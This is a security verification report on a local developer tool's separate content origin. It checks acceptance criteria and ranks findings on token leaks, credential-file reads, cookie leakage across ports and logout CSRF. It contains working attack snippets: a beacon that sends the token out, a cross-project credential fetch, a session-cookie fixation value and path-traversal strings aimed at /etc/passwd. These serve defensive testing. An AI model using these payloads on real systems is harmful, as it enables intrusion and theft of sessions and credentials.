# Blind verification - B047 (project pages on a separate content origin)

Date: 2026-10-02. Method: drove the built web server from a scratch copy (`/private/tmp/b047v/app`,
own `out/`), app on 127.0.0.1:18480, content origin 127.0.0.1:18481, `HARNESS_USER_DATA` in scratch.
Headless Chromium through playwright-cli, plus curl. Test projects alpha, beta, gamma under
`/private/tmp/b047v/projects`. Dev servers on 18490 (python), 18491 (header logger), 18492 (TCP
forward to the app). Nothing remote touched. All servers, herdr sessions and the browser I started
are stopped.

## Verdict per Done-when line

| # | Done when | Result | Evidence |
|---|-----------|--------|----------|
| 1 | `/files` and `/preview/<port>` on a second port, unguessable token in path, no login cookie needed | HOLDS | `files:frame` returns `http://127.0.0.1:18481/<43-char base64url token>/files/<id>/...`. curl with no cookie and the token: 200. Token is new at each start: old token gave 403 after a restart. |
| 2 | Content-origin page cannot open `/ws` on the app; missing or wrong token gets 403 | HOLDS | Sandboxed project page: `new WebSocket('ws://127.0.0.1:18480/ws')` -> error. curl upgrade with session cookie and `Origin: http://127.0.0.1:18481` -> 403, `Origin: null` -> 403, same origin -> 101. No token, wrong token (`/AAAA.../files/...`), `/files/...` -> 403. |
| 3 | Dev-server page through the preview cannot open `/ws` | HOLDS (for `/ws`) | Page at `/<token>/preview/18490/` -> WebSocket to app `/ws` -> error. A told port that forwards to the app (18492) gets the login page; `/ws` through it -> error (session cookie stripped). BUT see finding 1: the same page reads every project's files. |
| 4 | HTML page with relative image and CSS renders them | HOLDS | Direct file, Artifacts tab and Board evidence: background rgb(0,128,0) from CSS, image naturalWidth 80, inline and external script ran. Dev server through preview: root-path `/css/s.css` and `/red.png` plus relative `red.png` all load. Screenshots below. |
| 5 | Files, Artifacts, Board evidence and Browser tabs open pages through the content origin; desktop still works | HOLDS | Files tab image `src` = content origin. Artifacts iframe `src` = content origin, `sandbox="allow-scripts"`. Board evidence HTML opens in the Browser tab frame from content origin. Browser tab: `http://localhost:18490/` -> `/<token>/preview/18490/`. Desktop: `scripts/e2e.mjs` 25/25, `scripts/evidence-check.mjs` 16/16 (Electron, scratch copy). `scripts/web-check.mjs` 85/85. Note: the Files tab shows `.html` as source only; it does not render it. |
| 6 | `npm run typecheck` and `npx vitest run` pass | HOLDS | Run in `madhoobing-harness-ui`: typecheck exit 0; vitest 24 files, 124 tests passed, exit 0. |

Overall: the six lines hold as written. The Goal ("a project page cannot drive the app") holds for
the `/ws` socket. One high finding breaks the wider intent: a preview page holds the token and is
same-origin with every project's files.

## Findings, ranked

1. HIGH - A dev-server page in the preview reads every project's files, including `.factory/credentials.md`.
   The preview page runs unsandboxed on the content origin. Its own path holds the token
   (`location.pathname.split('/')[1]`). `/files` is on the same origin, so `fetch('/<token>/files/<id>/...')`
   is a same-origin read. Project ids are `sha1(path).slice(0,10)`, so they are easy to compute.
   Proof: page on 18490 got `200 SECRET-CREDS-ALPHA` (alpha `.factory/credentials.md`) and
   `200 BETA-PRIVATE` (another project). Screenshot `B047-verify-preview-reads-credentials.png`.
   Any third-party script in a previewed app (a dependency, an ad, user content) gets this.
   `/files` also serves `.git/config` and `credentials.md` to any holder of the token.

2. MEDIUM - A sandboxed project HTML page can send the token out.
   CSP `sandbox allow-scripts` blocks reads (fetch failed, localStorage blocked), but `location.href`
   still holds the token. A beacon `new Image().src='http://127.0.0.1:18491/leak?p='+location.pathname`
   arrived with the full token. With `--content-origin` on a public url (the phone case), whoever
   gets the token reads all projects until the server restarts.

3. MEDIUM - The app session cookie and the preview cookie reach every port on the host.
   Cookies ignore ports. Visiting a dev server directly at `http://127.0.0.1:18491/` sent
   `harness_session=<id>; harness_preview=18490.<token>` to it. With that session, a plain
   client without an Origin header opens `/ws` (curl: 101). The preview proxy strips both cookies,
   so this is only for direct visits on the same host name. The preview cookie (new with this
   change) puts the token in that leak too.

4. MEDIUM - A dev server can sign the user out of the app (or fixate a cookie).
   The proxy passes the upstream `Set-Cookie` through. `/setc` returning `harness_session=evil; Path=/`
   replaced the real session when the preview url was opened top-level; the app then redirected
   to `/login`. In the framed case Chromium did not store it in my run. The proxy should drop
   upstream cookies named `harness_session` and `harness_preview`.

5. LOW - Logout CSRF from the content origin. `fetch('http://127.0.0.1:18480/logout',{method:'POST',mode:'no-cors',credentials:'include'})`
   from a preview page signed the user out. `/logout` does not check Origin. Same-site cookie is sent
   because the two origins share a host.

6. LOW - The app can be framed inside its own Browser tab. A dev page that sets
   `location.href='http://127.0.0.1:18480/'` loads the full app in the Browser frame
   (`frame-ancestors 'self'` allows it, the frame has no sandbox attribute). The dev page loses its
   handle on navigation, so I found no way to drive it. Framing the app from the dev page itself is
   blocked (console: violates `frame-ancestors 'self'`).

7. LOW - Token shown in the app UI. The Browser tab address bar shows `http://127.0.0.1:18481/<token>/preview/...`
   and "Open in browser" puts the token url in browser history. File responses have no
   `Cache-Control: no-store`, so token urls sit in the disk cache.

8. LOW (test hygiene, not this ticket) - `scripts/e2e.mjs`, `evidence-check.mjs` and `web-check.mjs`
   leave `herdr server` processes running for their temp fixture projects. I stopped the ones from my runs by PID.

9. LOW (environment) - `madhoobing-harness-ui/node_modules/electron` has no `dist/` or `path.txt`,
   so `npm run e2e` fails with "Electron failed to install correctly" in the real folder. I ran the desktop
   checks in a scratch copy with its own Electron 33.4.11 binary.

## Attacks that held

- Path traversal: `..%2f`, `%2e%2e%2f..` to `/etc/passwd` -> 403; `files/..%2f..%2fetc/passwd` -> 404. `../` that normalizes into a sibling project resolves to a valid url (the token grants all projects anyway).
- Preview of the app port or content port: `/<token>/preview/18480/` and `/18481/` -> 403. Dev-server redirects to `http://localhost:18480/`, `http://127.0.0.1:18480/`, `http://localhost:18481/`, an untold port -> rewritten under `/preview/` and refused with 403.
- Untold port cookie, port cookie without token -> 403 (web-check). Content-origin upgrade to `/<token>/ws` and `/<token>/preview/18480/ws` -> 404.
- Referer: dev server saw `referer: http://127.0.0.1:18480/` (no token). File responses carry `Referrer-Policy: no-referrer`.
- Logs: token not in the server log, the python dev-server log, or the app HTML page. Error pages ("Forbidden", "Not found", "That port is not a project's.") carry no token.
- Handoff file accepts only `http(s)://` and `file://`, so no `javascript:` url reaches the frame.

## Screenshots

- `.factory/artifacts/B047-verify-direct-page.png`
- `.factory/artifacts/B047-verify-files-tab.png`
- `.factory/artifacts/B047-verify-artifacts-tab.png`
- `.factory/artifacts/B047-verify-browser-tab.png`
- `.factory/artifacts/B047-verify-board-evidence.png`
- `.factory/artifacts/B047-verify-preview-reads-credentials.png`
